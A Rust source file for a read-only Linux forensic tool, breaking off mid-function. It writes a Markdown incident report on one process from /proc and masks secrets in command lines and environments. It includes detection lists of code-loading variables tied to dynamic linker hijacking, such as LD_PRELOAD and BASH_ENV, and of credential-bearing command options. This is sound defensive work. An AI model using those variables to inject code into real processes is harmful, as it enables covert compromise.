// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! Everything about one process as a Markdown file, for an incident ticket or a case folder:
//! what it is and how it was started, the chain of processes above it and everything it started,
//! what it listens on and talks to, its privileges and isolation, what it has open and mapped,
//! the signs that it hides what it is, its executable's SHA-256 and package, and its raw /proc
//! files. It only reads.
//!
//! /proc is live: the file is what the process looked like when it was written. Reading another
//! user's exe link, environ, fd and maps needs root (a ptrace PTRACE_MODE_READ_FSCREDS check,
//! proc_pid_exe(5), proc_pid_environ(5)); without it those parts say they couldn't be read.

use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::fmt::Write as _;

use super::{cell, header, table};
use crate::distro::{Distro, Family};
use crate::security::Ctx;
use crate::sys::preload::Level;
use crate::sys::proc;
use crate::sys::proctree::{self, Sample};
use crate::util::{fmt_bytes, fmt_local, sanitize};

/// Environment variables whose values the file keeps: what a responder reads to tell how the
/// process was started and whether its loading was tampered with. Every other variable is listed
/// by name only, because environments carry passwords and tokens under any name.
const ENV_SHOWN: &[&str] = &[
    "LD_PRELOAD", "LD_AUDIT", "LD_LIBRARY_PATH", "LD_BIND_NOW", "PATH", "PWD", "OLDPWD", "HOME", "USER", "LOGNAME", "SHELL", "TERM", "LANG",
    "SUDO_USER", "SUDO_UID", "SUDO_GID", "SUDO_COMMAND", "SSH_CONNECTION", "SSH_CLIENT", "SSH_TTY", "DISPLAY", "XDG_SESSION_ID", "INVOCATION_ID",
    "HISTFILE", "HISTSIZE", "HISTFILESIZE", "HISTCONTROL", "PROMPT_COMMAND", "BASH_ENV", "ENV", "PYTHONPATH", "PYTHONSTARTUP", "PYTHONHOME",
    "NODE_OPTIONS", "NODE_PATH", "PERL5LIB", "PERL5OPT", "RUBYOPT", "RUBYLIB", "JAVA_TOOL_OPTIONS", "_JAVA_OPTIONS", "http_proxy", "https_proxy",
    "HTTP_PROXY", "HTTPS_PROXY", "all_proxy", "ALL_PROXY", "no_proxy", "NO_PROXY", "container",
];

/// Variables that make a program load or run more code than its own, and why each matters.
const ENV_LOADS: &[(&str, &str)] = &[
    ("LD_PRELOAD", "libraries loaded into it before all others (ATT&CK T1574.006, Dynamic Linker Hijacking)"),
    ("LD_AUDIT", "libraries the dynamic linker loads to watch it (ld.so(8))"),
    ("LD_LIBRARY_PATH", "directories searched for libraries before the system ones (ld.so(8))"),
    ("BASH_ENV", "a file bash runs before a script (bash(1))"),
    ("PROMPT_COMMAND", "a command bash runs before every prompt (bash(1))"),
    ("PYTHONSTARTUP", "a file Python runs when it starts interactively"),
    ("NODE_OPTIONS", "options (such as --require) Node.js takes for every start"),
    ("PERL5OPT", "options (such as -M) Perl takes for every start"),
    ("RUBYOPT", "options (such as -r) Ruby takes for every start"),
    ("JAVA_TOOL_OPTIONS", "options (such as -javaagent) every JVM takes"),
];

/// A code block's text: sanitized, and unable to close the block early.
fn code(s: &str) -> String {
    sanitize(s).replace("```", "'''")
}

/// What stands in the file for a password or a token.
const LEFT_OUT: &str = "(left out)";

/// Whether an option or variable is named for a secret it holds: --password, --auth-token,
/// PGPASSWORD, DB_PASS, trustStorePassword; not --password-file, which names a file.
fn secret_name(name: &str) -> bool {
    let n = name.to_ascii_lowercase();
    let parts: Vec<&str> = n.split(['-', '_', '.', ':']).filter(|p| !p.is_empty()).collect();
    if parts.last().is_none_or(|l| ["file", "path", "fd", "stdin", "command", "env"].contains(l)) {
        return false;
    }
    // (not every name that ends in "pass": --bypass is none)
    let says = |p: &&str| matches!(*p, "pass" | "pwd" | "credentials" | "requirepass" | "masterauth" | "storepass" | "keypass") || ["password", "passwd", "passphrase", "secret", "token", "apikey"].iter().any(|s| p.ends_with(s));
    parts.iter().any(says) || parts.windows(2).any(|w| matches!(w, ["api" | "access" | "account", "key"]))
}

/// A name and nothing else, for telling "password: x" from "bob:password:x".
fn plain_name(name: &str) -> bool {
    !name.is_empty() && name.bytes().all(|b| b.is_ascii_alphanumeric() || b"-_.".contains(&b))
}

/// The header whose value is a scheme and what goes with it.
fn is_authorization(name: &str) -> bool {
    name.eq_ignore_ascii_case("authorization") || name.eq_ignore_ascii_case("proxy-authorization")
}

/// What an option takes whose name doesn't say that it is a secret.
#[derive(Clone, Copy)]
enum Takes {
    /// A secret right behind it, without a space: mysql's -p alone asks for the password.
    Glued,
    /// A secret, right behind it or as the next word.
    Secret,
    /// A name, this character, and the password.
    Login(char),
}

/// Such options: the program (with a * the start of its name), the option, what it takes.
const SECRET_OPTIONS: [(&str, &str, Takes); 16] = [
    ("mysql*", "-p", Takes::Glued),
    ("mariadb*", "-p", Takes::Glued),
    ("sshpass", "-p", Takes::Secret),
    ("curl", "-u", Takes::Login(':')),
    ("curl", "--user", Takes::Login(':')),
    ("curl", "-U", Takes::Login(':')),
    ("curl", "--proxy-user", Takes::Login(':')),
    ("redis-cli", "-a", Takes::Secret),
    ("ldap*", "-w", Takes::Secret),
    ("smbclient", "-U", Takes::Login('%')),
    ("rpcclient", "-U", Takes::Login('%')),
    ("net", "-U", Takes::Login('%')),
    ("useradd", "-p", Takes::Secret),
    ("usermod", "-p", Takes::Secret),
    ("ssh-keygen", "-N", Takes::Secret),
    // docker login, podman login, az login
    ("login", "-p", Takes::Secret),
];
/// What sshpass starts, with a -p of its own that is a port.
const AFTER_SSHPASS: [&str; 4] = ["ssh", "scp", "sftp", "rsync"];
/// How a statement of SQL starts: after "mysql -e a; select b" the options are still mysql's.
const SQL: [&str; 12] = ["select", "insert", "update", "delete", "create", "alter", "drop", "grant", "flush", "show", "set", "use"];

/// A walk over a command line, or any line, that leaves the secrets in it out.
#[derive(Default)]
struct Mask {
    /// The options the program named last takes a secret with, until each is met.
    options: Vec<(&'static str, Takes)>,
    /// What the next word is.
    next: Next,
    /// It is within a statement of SQL about an account: what comes after BY and PASSWORD is a password.
    account: bool,
}

/// See [`Mask::next`].
#[derive(Clone, Copy, Default)]
enum Next {
    #[default]
    Plain,
    /// A password or a token.
    Secret,
    /// A name, this character, and a password.
    Login(char),
    /// The value of an Authorization header: a scheme and what goes with it.
    Header,
}

impl Mask {
    /// One argument of a program. A secret in it goes on to its end, whatever is in it, but in a `command` for
    /// a shell (after -c) it ends with its word.
    fn argument(&mut self, a: &str, command: bool) -> String {
        let (options, account) = (self.options.clone(), self.account);
        let s = self.text(a, !command);
        // the words in it say nothing about the arguments after it
        if a.is_empty() || a.contains(char::is_whitespace) {
            (self.options, self.next) = (options, Next::Plain);
        }
        self.account = account;
        s
    }

    /// The text without its secrets. `whole`: it is one argument, not a line of several words, so that a secret
    /// right at its start goes on to its end.
    fn text(&mut self, s: &str, mut whole: bool) -> String {
        let mut out = String::with_capacity(s.len());
        // how far it is read, whether a word starts there, and whether the first of a command does
        let (mut at, mut starts, mut first) = (0, true, !whole);
        // the word before; whether the value of an option stands right behind it
        let (mut before, mut glued) = ("", false);
        while let Some(c) = s[at..].chars().next() {
            let rest = &s[at..];
            if starts && !matches!(self.next, Next::Plain) && (whole || !c.is_whitespace()) {
                let next = std::mem::take(&mut self.next);
                // (an option after --password: the program asks for it)
                let asks = rest.starts_with('-') && !glued && !matches!(next, Next::Header);
                glued = false;
                if !asks && let Some((n, shown)) = self.value(rest, next, whole) {
                    out.push_str(&shown);
                    at += n;
                    (starts, first, whole) = (false, false, false);
                    continue;
                }
            }
            // the end of a word or of a command, or a command within one
            let ends = matches!(c, ';' | '|') || c == '&' && rest[1..].starts_with(['&', ' ']);
            let opens = matches!(c, '(' | '`');
            if ends || opens || c.is_whitespace() {
                if ends || opens {
                    // (select count(*) is within one of mysql's)
                    first |= ends || self.options.is_empty();
                    before = "";
                    (self.next, self.account) = (Next::Plain, false);
                }
                (starts, whole) = (true, false);
                out.push(c);
                at += c.len_utf8();
                continue;
            }
            // what is in quotes is an argument, or a name in front of its value
            if let Some((q, inner)) = quoted(rest) {
                let n = inner.len() + 2 * q.len();
                if (secret_name(inner) || is_authorization(inner))
                    && let Some(gap) = to_value(&rest[n..], &[":", "=>", "="])
                    && let Some((k, shown)) = listed_value(&rest[n + gap..])
                {
                    out.push_str(&rest[..n + gap]);
                    out.push_str(shown);
                    at += n + gap + k;
                } else {
                    out.push_str(q);
                    out.push_str(&self.argument(inner, !before.starts_with('-') || runs(before)));
                    out.push_str(q);
                    at += n;
                }
                (starts, first, whole, before) = (false, false, false, "");
                continue;
            }
            let mut t = &rest[..token(rest)];
            if t.is_empty() {
                // a bracket or a comma
                starts = matches!(c, '{' | '[' | '<' | '>');
                whole = false;
                out.push(c);
                at += c.len_utf8();
                continue;
            }
            if starts && let Some(i) = self.options.iter().position(|(o, _)| rest.strip_prefix(o).is_some_and(|v| !o.starts_with("--") || v.is_empty() || v.starts_with(['=', ' ']))) {
                let (o, takes) = self.options.remove(i);
                let o = if rest[o.len()..].starts_with('=') { &rest[..=o.len()] } else { o };
                glued = !rest[o.len()..].is_empty() && !rest[o.len()..].starts_with(char::is_whitespace);
                self.next = match takes {
                    Takes::Glued if !glued => Next::Plain,
                    Takes::Glued | Takes::Secret => Next::Secret,
                    Takes::Login(c) => Next::Login(c),
                };
                out.push_str(o);
                at += o.len();
                (starts, first, before) = (glued, false, o);
                continue;
            }
            if let Some((from, to)) = userinfo(rest, t) {
                out.push_str(&rest[..from]);
                out.push_str("(credentials removed)");
                at += to;
                (starts, first, whole) = (false, false, false);
                continue;
            }
            // NAME=value and --name=value, in an address (?a=1&token=x) or a list (user=u,password=x) too
            if let Some(name) = t.strip_suffix('=') {
                let v = &rest[t.len()..];
                out.push_str(t);
                at += t.len();
                if starts {
                    before = t;
                }
                if name.is_empty() && self.account {
                    self.next = Next::Secret; // SET PASSWORD FOR x = 'y'
                } else if holds_secret(name, v) {
                    let n = if whole { v.len() } else { reach(v, true, &[',', '&']) };
                    if !says_nothing(&v[..n]) {
                        out.push_str(LEFT_OUT);
                        at += n;
                        (starts, first, whole) = (false, false, false);
                    }
                }
                // (the value of --name=mysql is no program)
                starts &= !name.starts_with('-');
                continue;
            }
            if starts {
                let is = |w: &str| t.eq_ignore_ascii_case(w);
                if first && !SQL.iter().any(|w| is(w)) {
                    self.options.clear();
                }
                self.program(t);
                // what is handed to a program that reads a password: echo x | sudo -S id
                if first && matches!(t, "echo" | "printf") {
                    let n = reach(rest, false, &[]);
                    if n > t.len() && rest[n..].trim_start().strip_prefix('|').is_some_and(reads_password) {
                        out.push_str(&format!("{t} {LEFT_OUT}"));
                        at += n;
                        (starts, first, before) = (false, false, "");
                        continue;
                    }
                }
                let after = rest[t.len()..].trim_start();
                if is("identified") || (is("user") || is("role")) && ["create", "alter"].iter().any(|w| before.eq_ignore_ascii_case(w)) || is("password") && before.eq_ignore_ascii_case("set") {
                    self.account = true;
                } else if is("requirepass") || is("masterauth") || self.account && (is("by") || is("password") && after.starts_with(['\'', '"', '\\'])) {
                    self.next = Next::Secret;
                } else if is("password") && after.strip_prefix('(').is_some_and(|v| quoted(v).is_some()) {
                    // (PASSWORD('x') in SQL)
                    t = &rest[..rest.len() - after.len() + 1];
                    self.next = Next::Secret;
                } else if t.starts_with('-') && (t.starts_with("--") || t.len() > "-pass".len()) && secret_name(t) {
                    self.next = Next::Secret;
                } else if plain_name(t) && !t.starts_with('-') && secret_name(t) && after.len() < rest.len() - t.len() && !after.starts_with("==") && let Some(gap) = to_value(after, &["="]) {
                    // a line of a configuration file: there the value goes on to the end
                    let v = &after[gap..];
                    let n = if quoted(v).is_some() { reach(v, true, &[',']) } else { reach(v, false, &[]) };
                    if !says_nothing(&v[..n]) {
                        out.push_str(&rest[..rest.len() - v.len()]);
                        out.push_str(LEFT_OUT);
                        at += rest.len() - v.len() + n;
                        (starts, first, before) = (false, false, "");
                        continue;
                    }
                }
            }
            if let Some(v) = rest.strip_prefix("pass:").filter(|v| !v.is_empty()) {
                // openssl's -passin
                let n = if whole { v.len() } else { reach(v, true, &[]) };
                if !says_nothing(&v[..n]) {
                    out.push_str("pass:");
                    out.push_str(LEFT_OUT);
                    at += "pass:".len() + n;
                    (starts, first, whole) = (false, false, false);
                    continue;
                }
            }
            // a header, or a setting: the name, and the value after it
            let header = t.get(.."authorization:".len()).filter(|h| h.eq_ignore_ascii_case("authorization:"));
            let named = header.or(Some(t)).and_then(|t| t.strip_suffix(':')).filter(|n| is_authorization(n) || plain_name(n) && secret_name(n));
            if let Some(name) = named.filter(|n| rest.len() > n.len() + 1) {
                t = &rest[..=name.len()];
                self.next = if is_authorization(name) { Next::Header } else { Next::Secret };
                if whole {
                    // all that follows is its value
                    out.push_str(t);
                    at += t.len();
                    let v = &s[at..];
                    out.push_str(&v[..v.len() - v.trim_start().len()]);
                    at += v.len() - v.trim_start().len();
                    (starts, first) = (true, false);
                    continue;
                }
            }
            out.push_str(t);
            at += t.len();
            if starts {
                before = t;
            }
            (starts, first, whole) = (!matches!(self.next, Next::Plain), false, false);
        }
        out
    }

    /// The program this word names, if it is one with such options.
    fn program(&mut self, w: &str) {
        let name = w.rsplit('/').next().unwrap_or(w);
        // (/var/lib/mysql is its data)
        if w != name && ["/var/", "/etc/", "/srv/", "/run/"].iter().any(|d| w.starts_with(d)) {
            return;
        }
        let its: Vec<(&str, Takes)> = SECRET_OPTIONS.iter().filter(|(p, ..)| p.strip_suffix('*').map_or(name == *p, |p| name.starts_with(p))).map(|(_, o, t)| (*o, *t)).collect();
        if !its.is_empty() || AFTER_SSHPASS.contains(&name) {
            self.options = its;
        }
    }

    /// The word at the start of `s`, which was announced as `next`: how much of `s` it is, and what is shown
    /// for it. None when it is no secret.
    fn value(&mut self, s: &str, next: Next, whole: bool) -> Option<(usize, String)> {
        let word = |s: &str| if whole { s.len() } else { reach(s, true, &[]) };
        let n = word(s);
        match next {
            // IDENTIFIED BY PASSWORD 'x', SET PASSWORD = PASSWORD('x')
            Next::Secret if self.account && s[..token(s)].eq_ignore_ascii_case("password") => {
                self.next = Next::Secret;
                None
            }
            Next::Login(by) => {
                let login = |w: &str| w.split_once(by).filter(|(_, p)| !p.is_empty()).map(|(u, _)| format!("{u}{by}{LEFT_OUT}"));
                let shown = match quoted(s).filter(|(q, i)| !whole && i.len() + 2 * q.len() == n) {
                    Some((q, inner)) => login(inner).map(|l| format!("{q}{l}{q}")),
                    None => login(&s[..n]),
                };
                shown.map(|l| (n, l))
            }
            Next::Header => {
                let scheme = s.split(char::is_whitespace).next().filter(|w| ["bearer", "basic", "digest", "token"].iter().any(|k| w.eq_ignore_ascii_case(k)));
                let from = scheme.map_or(0, |w| s.len() - s[w.len()..].trim_start().len());
                if from == s.len() {
                    self.next = Next::Header;
                }
                let n = from + word(&s[from..]);
                (!says_nothing(&s[from..n])).then(|| (n, LEFT_OUT.into()))
            }
            _ => (!says_nothing(&s[..n])).then(|| (n, LEFT_OUT.into())),
        }
    }
}

/// Whether the word after this one is a command for a shell: sh -c, bash -lc, su --command.
fn runs(option: &str) -> bool {
    option.starts_with('-') && !option.starts_with("--") && option.ends_with('c') || option.trim_end_matches('=') == "--command"
}

/// The quote a text starts with, and what stands between it and the next one like it: 'x', "x", and \"x\" in a
/// string within a string. None where there is no second one.
fn quoted(s: &str) -> Option<(&str, &str)> {
    let q = ["\\\"", "\\'", "\"", "'"].iter().find_map(|q| s.starts_with(q).then(|| &s[..q.len()]))?;
    let inner = &s[q.len()..];
    let end = inner.match_indices(q).map(|(i, _)| i).find(|i| !inner[..*i].ends_with('\\'))?;
    Some((q, &inner[..end]))
}

/// How far the word at the start of `s` goes, with what is in quotes: to a space (without `spaces` it is
/// the whole command), to the end of the command, or to one of `ends`. The quotes and brackets behind it
/// that close something around it aren't part of it.
fn reach(s: &str, spaces: bool, ends: &[char]) -> usize {
    if s.starts_with(LEFT_OUT) {
        return LEFT_OUT.len();
    }
    let (mut i, mut end) = (0, 0);
    while let Some(c) = s[i..].chars().next() {
        let rest = &s[i..];
        if c == '\\' && i > 0 {
            i += rest.chars().take(2).map(char::len_utf8).sum::<usize>();
            end = i;
        } else if let Some((q, inner)) = quoted(rest) {
            i += inner.len() + 2 * q.len();
            end = i;
        } else if matches!(c, ';' | '|') || rest.starts_with("&&") || c.is_whitespace() && spaces || ends.contains(&c) {
            break;
        } else {
            i += c.len_utf8();
            if !c.is_whitespace() && !")]}`\"',".contains(c) {
                end = i;
            }
        }
    }
    end
}

/// How long the token at the start of `s` is: to a space, a quote, a bracket, or what separates commands
/// and the parts of a list or an address; with the = after a name.
fn token(s: &str) -> usize {
    let end = s.char_indices().find(|(i, c)| c.is_whitespace() || ";|()`'\"{}[]<>,?&=".contains(*c) || *c == '\\' && s[i + 1..].starts_with(['\'', '"']));
    end.map_or(s.len(), |(i, c)| if c == '=' { i + 1 } else { i })
}

/// Where the value starts when one of these marks comes next.
fn to_value(s: &str, marks: &[&str]) -> Option<usize> {
    let after = marks.iter().find_map(|m| s.trim_start().strip_prefix(m))?;
    Some(s.len() - after.trim_start().len())
}

/// The value after a name in quotes, as in JSON: how long it is, and what is shown for it. None for a list
/// or an object, which has names of its own.
fn listed_value(v: &str) -> Option<(usize, &'static str)> {
    let n = quoted(v).map_or_else(|| reach(v, true, &[',', '&']), |(q, inner)| inner.len() + 2 * q.len());
    (!v.starts_with(['{', '[']) && !says_nothing(&v[..n])).then_some((n, LEFT_OUT))
}

/// Whether this is no secret: nothing, or a command whose answer is one, which is worth seeing.
fn says_nothing(value: &str) -> bool {
    let v = value.trim_matches(['\'', '"', '\\', ' ']);
    v.is_empty() || v.starts_with("$(") || v.starts_with('`')
}

/// Whether the command at the start of `s`, behind a pipe, reads a password from it.
fn reads_password(s: &str) -> bool {
    let words = || s[..reach(s, false, &[])].split_whitespace();
    let sudo = words().any(|w| w.ends_with("sudo")) && words().any(|w| w.starts_with('-') && !w.starts_with("--") && w.contains('S'));
    sudo || words().any(|w| w.ends_with("chpasswd") || matches!(w, "--stdin" | "--password-stdin"))
}

/// Where the account and its password stand in the address `s` starts with, whose first token is `t`: from
/// where, and where the @ behind them is. Proxies are written without a scheme too. (nginx:1.27@sha256:… is
/// an image, sftp:bob@host has no password, and git@ in ssh://git@host is no secret, where
/// https://TOKEN@host is one.)
fn userinfo(s: &str, t: &str) -> Option<(usize, usize)> {
    let from = t.find("://").map(|i| i + 3);
    if from.is_none() && (t.ends_with('=') || !t.contains(':')) {
        return None;
    }
    let start = from.unwrap_or(0);
    let ends = |c: char| c.is_whitespace() || "/?#\"'<>".contains(c);
    let at = start + s[start..].char_indices().take(512).take_while(|(_, c)| !ends(*c)).filter(|(_, c)| *c == '@').last()?.0;
    let user = &s[start..at];
    let (name, password) = user.split_once(':').unwrap_or((user, ""));
    let is = match from {
        Some(_) => !password.is_empty() || !name.is_empty() && t.contains("http"),
        None => !password.is_empty() && !name.is_empty() && !name.contains('@') && !matches!(name, "mailto" | "sip" | "sftp") && !s[at..].starts_with("@sha256:"),
    };
    is.then_some((start, at))
}

/// Whether NAME=value has a secret for its value; PWD=/srv is a directory.
fn holds_secret(name: &str, value: &str) -> bool {
    secret_name(name) && !value.is_empty() && !(name.eq_ignore_ascii_case("pwd") && value.starts_with('/'))
}

/// A process's arguments with the passwords and tokens in them left out, where an option, a name or
/// the program says that is what they are. Command lines are evidence, so the rest stays as it ran.
fn without_secrets(args: &[String]) -> Vec<String> {
    let (mut m, mut command) = (Mask::default(), false);
    let shown = |a: &String| {
        let s = m.argument(a, command);
        command = runs(a);
        s
    };
    args.iter().map(shown).collect()
}

/// [`without_secrets`] for a line of text: a command line in one string, typed or in a log, and what a
/// configuration file, JSON or SQL has for a password. Where a secret ends is told by quotes, else it is at a
/// space or at the end of the command, so that nothing that ran is hidden behind one. No such list is complete.
pub(crate) fn line_without_secrets(line: &str) -> String {
    Mask::default().text(line, false)
}

/// A process's command line without its secrets: by its arguments, as long as they are those of `line`.
pub(crate) fn shown_command(pid: i32, line: &str) -> String {
    let (raw, _) = proc::strings(format!("/proc/{pid}/cmdline"), proc::ARGS_MAX).unwrap_or_default();
    let args: Vec<String> = raw.split(|b| *b == 0).filter(|a| !a.is_empty()).map(|a| sanitize(&String::from_utf8_lossy(a))).collect();
    match line.strip_prefix(&args.join(" ")) {
        // (what is left is the mark of a line that was cut)
        Some(rest) if !args.is_empty() => without_secrets(&args).join(" ") + rest,
        _ => line_without_secrets(line),
    }
}

/// The environment as (name, value shown or None), from /proc/PID/environ's NUL-separated
/// text, and how many entries weren't NAME=value with a name the shell would take. Programs
/// that rewrite their process title (sshd, postgres, nginx: setproctitle) write over the area
/// the environment was in, and those leftovers are what such entries are.
fn environment(raw: &[u8]) -> (Vec<(String, Option<String>)>, usize) {
    let mut bad = 0;
    let env = raw
        .split(|b| *b == 0)
        .filter(|e| !e.is_empty())
        .filter_map(|e| {
            let e = String::from_utf8_lossy(e);
            let Some((name, value)) = e.split_once('=') else {
                bad += 1;
                return None;
            };
            let ok = name.chars().next().is_some_and(|c| c.is_ascii_alphabetic() || c == '_') && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_');
            if !ok {
                bad += 1;
                return None;
            }
            let shown = ENV_SHOWN.contains(&name).then(|| sanitize(&line_without_secrets(value)));
            Some((sanitize(name), shown))
        })
        .collect();
    (env, bad)
}

/// "11804 kB" (as /proc/PID/status writes sizes) in the panel's units; other text as it is.
fn kib(v: &str) -> String {
    v.trim().strip_suffix(" kB").and_then(|n| n.trim().parse::<u64>().ok()).map(|n| fmt_bytes(n * 1024)).unwrap_or_else(|| v.to_string())
}

/// What the flags of an `rpm -V` line say changed (rpm(8), VERIFY OPTIONS).
pub(crate) fn rpm_flags(flags: &str) -> Vec<&'static str> {
    let names = [('S', "size"), ('M', "mode"), ('5', "digest"), ('D', "device"), ('L', "link"), ('U', "owner"), ('G', "group"), ('T', "modification time"), ('P', "capabilities")];
    flags.chars().filter_map(|c| names.iter().find(|(f, _)| *f == c).map(|(_, n)| *n)).collect()
}

/// Whether `path` still matches what package `pkg` installed, by the package manager's own
/// check: rpm -V (size, digest, mode, owner, time), dpkg --verify (MD5 sums) or pacman -Qkk.
/// The package database is on this machine, so root can change it as well.
fn verify_file(family: Family, pkg: &str, path: &str) -> String {
    let argv: Vec<&str> = match family {
        Family::Rhel => vec!["rpm", "-V", pkg],
        Family::Debian => vec!["dpkg", "--verify", pkg],
        Family::Arch => vec!["pacman", "-Qkk", pkg],
        Family::Other => return "not checked (no package manager the panel knows)".into(),
    };
    let o = crate::util::run(&argv);
    let text = format!("{}\n{}", o.out, o.err);
    if !o.ok() && text.trim().is_empty() {
        return format!("not checked: {}", o.reason());
    }
    // a merged /usr: the package may list /bin/x for what runs as /usr/bin/x (Debian 12, Ubuntu 22.04)
    let alias = ["/usr/bin/", "/usr/sbin/", "/usr/lib/", "/usr/lib64/"].iter().find(|p| path.starts_with(*p)).map(|_| &path[4..]);
    let line = text.lines().find(|l| l.split_whitespace().any(|w| {
        let w = w.trim_end_matches(':');
        w == path || Some(w) == alias
    }));
    let tool = argv[..2].join(" ");
    match (family, line) {
        (_, None) if o.code == 127 => format!("not checked: {} is missing", argv[0]),
        (_, None) => format!("matches the package ({tool})"),
        (Family::Rhel, Some(l)) if l.trim_start().starts_with("missing") => format!("**missing from disk** by {tool}"),
        (Family::Rhel, Some(l)) => {
            let f = rpm_flags(l.split_whitespace().next().unwrap_or(""));
            if f.is_empty() { format!("matches the package ({tool})") } else { format!("**differs from the package**: {} ({tool})", f.join(", ")) }
        }
        (Family::Debian, Some(l)) => {
            if l.split_whitespace().next().is_some_and(|f| f.chars().nth(2) == Some('5')) { format!("**differs from the package**: its MD5 sum ({tool})") } else { format!("matches the package ({tool})") }
        }
        (_, Some(l)) => format!("**differs from the package**: {} ({tool})", sanitize(l.trim())),
    }
}

/// Whose file the program is that runs from PATH and is the file `m`. The package is named only for the file that is
/// there now: a container, or a mount that anybody can make for himself, has another one at the same name.
fn package_rows(ctx: &Ctx, path: &str, m: &std::fs::Metadata) -> Vec<Vec<String>> {
    use std::os::unix::fs::MetadataExt;
    match crate::sys::forensics::evidence::package_of(ctx, path.as_bytes(), (m.dev(), m.ino())) {
        Ok(pkg) => vec![vec!["Package".into(), pkg.clone()], vec!["Matches its package".into(), verify_file(ctx.family, &pkg, path)]],
        Err(why) => vec![vec!["Package".into(), format!("none: {why}")]],
    }
}

/// One mapped file or area of /proc/PID/maps: the permission sets of its regions, how many.
#[derive(Default)]
struct Mapped {
    /// Each region's permissions as maps shows them, such as `r-xp` (no repeats).
    perms: BTreeSet<String>,
    /// How many regions.
    regions: usize,
}

/// What the memory map holds besides the files.
#[derive(Default, Debug, PartialEq)]
struct MapCounts {
    /// Anonymous executable regions: code that came from no file (JIT compilers make these,
    /// and so does injected code).
    anon_exec: usize,
    /// Regions writable and executable at once, file-backed or not.
    write_exec: usize,
}

/// The memory map: each file or [area] with its regions' permissions, and the counts above.
fn maps(text: &str) -> (BTreeMap<String, Mapped>, MapCounts) {
    let mut out: BTreeMap<String, Mapped> = BTreeMap::new();
    let mut n = MapCounts::default();
    for l in text.lines() {
        // address perms offset dev inode pathname (proc_pid_maps(5)); the path may hold spaces
        let mut rest = l;
        let mut fields = Vec::with_capacity(5);
        for _ in 0..5 {
            rest = rest.trim_start();
            let end = rest.find(' ').unwrap_or(rest.len());
            fields.push(&rest[..end]);
            rest = &rest[end..];
        }
        let perms = fields.get(1).copied().unwrap_or("");
        let path = rest.trim();
        n.write_exec += usize::from(perms.contains('w') && perms.contains('x'));
        if path.is_empty() {
            n.anon_exec += usize::from(perms.contains('x'));
            continue;
        }
        let m = out.entry(sanitize(path)).or_default();
        m.regions += 1;
        m.perms.insert(sanitize(perms));
    }
    (out, n)
}

/// The executable's SHA-256, read through /proc/PID/exe: that opens the program the process runs
/// even when its file has been deleted or replaced since (proc_pid_exe(5)).
/// Why a /proc file couldn't be read, in words rather than an OS error number: another user's
/// process is root's to look into (proc(5): a ptrace access-mode check), and a process that is gone
/// has nothing left to read.
fn unreadable(e: &std::io::Error) -> String {
    match e.kind() {
        std::io::ErrorKind::PermissionDenied => "root needed: it is another user's process".into(),
        std::io::ErrorKind::NotFound => "gone: the process has exited".into(),
        _ => {
            let t = e.to_string();
            t.split(" (os error").next().unwrap_or(&t).to_string()
        }
    }
}

fn exe_sha256(pid: i32) -> Result<String, String> {
    use sha2::{Digest, Sha256};
    use std::io::Read;
    let mut f = std::fs::File::open(format!("/proc/{pid}/exe")).map_err(|e| unreadable(&e))?;
    let mut h = Sha256::new();
    let mut buf = vec![0u8; 1 << 16];
    loop {
        let n = f.read(&mut buf).map_err(|e| unreadable(&e))?;
        if n == 0 {
            break;
        }
        h.update(&buf[..n]);
    }
    Ok(h.finalize().iter().map(|b| format!("{b:02x}")).collect())
}

/// When a process started, from its start time in clock ticks after boot.
fn started(start_ticks: u64, tck: u64, boot: u64) -> String {
    fmt_local((boot + start_ticks / tck.max(1)) as i64)
}

/// The processes under `pid`, depth first: (depth, sample), at most `max`.
fn descendants<'a>(pid: i32, by_parent: &HashMap<i32, Vec<&'a Sample>>, max: usize) -> Vec<(usize, &'a Sample)> {
    let mut out = Vec::new();
    let mut stack: Vec<(usize, &Sample)> = by_parent.get(&pid).map(|v| v.iter().rev().map(|s| (1, *s)).collect()).unwrap_or_default();
    while let Some((depth, s)) = stack.pop() {
        if out.len() >= max {
            break;
        }
        out.push((depth, s));
        // a cycle can't happen in /proc, but a PID reused between reads could make one
        if depth < 64
            && let Some(kids) = by_parent.get(&s.pid)
        {
            stack.extend(kids.iter().rev().map(|k| (depth + 1, *k)));
        }
    }
    out
}

/// The Markdown for process `pid`. `start` is its start time as the caller last saw it: when the
/// process has gone and its PID belongs to another one now, that is an error, not a wrong file.
pub fn build(d: &Distro, pid: i32, start: Option<u64>) -> Result<String, String> {
    let all: BTreeSet<i32> = std::fs::read_dir("/proc").into_iter().flatten().flatten().filter_map(|e| e.file_name().to_str()?.parse().ok()).collect();
    if !all.contains(&pid) {
        return Err(format!("process {pid} has exited"));
    }
    let samples = proctree::sample(&all);
    let by_pid: HashMap<i32, &Sample> = samples.iter().map(|s| (s.pid, s)).collect();
    let me = *by_pid.get(&pid).ok_or_else(|| format!("process {pid} has exited"))?;
    if start.is_some_and(|t| t != me.start) {
        return Err(format!("process {pid} has exited; its PID now belongs to another process ({})", me.comm));
    }
    let names = proc::user_names();
    let user = |uid: u32| names.get(&uid).cloned().unwrap_or_else(|| uid.to_string());
    let signs: HashMap<i32, Vec<crate::sys::suspect::Sign>> = proc::processes(&names).into_iter().filter(|p| !p.signs.is_empty()).map(|p| (p.pid, p.signs)).collect();
    let net = proctree::net_by_pid();
    let detail = proc::detail(pid, &proc::socket_descriptions());
    let tck = proc::clk_tck().max(1);
    let up = proc::uptime_secs();
    let boot = crate::util::now_epoch().saturating_sub(up);
    let ctx = Ctx::system(d.family);

    let mut s = header(d, &format!("Process {pid} ({})", cell(&me.comm)));
    s.push_str("A snapshot of one process from /proc, taken by the time above; it reads, it changes nothing.\n\n");

    // ---- what it is
    s.push_str("## The process\n\n");
    let status = |k: &str| detail.status.iter().find(|(x, _)| x == k).map(|(_, v)| v.clone()).unwrap_or_default();
    let loginuid = crate::util::read(&format!("/proc/{pid}/loginuid")).trim().to_string();
    let sessionid = crate::util::read(&format!("/proc/{pid}/sessionid")).trim().to_string();
    // 4294967295 is (uid_t)-1: no login set it (pam_loginuid(8) sets it at login)
    let login = match loginuid.as_str() {
        "" => "unknown".to_string(),
        "4294967295" => "none (not started from a login: a service, or the system)".to_string(),
        u => format!("{} (uid {u}), audit session {sessionid}", u.parse().map(user).unwrap_or_else(|_| u.to_string())),
    };
    let mut rows = vec![
        vec!["PID".into(), pid.to_string()],
        vec!["Name".into(), me.comm.clone()],
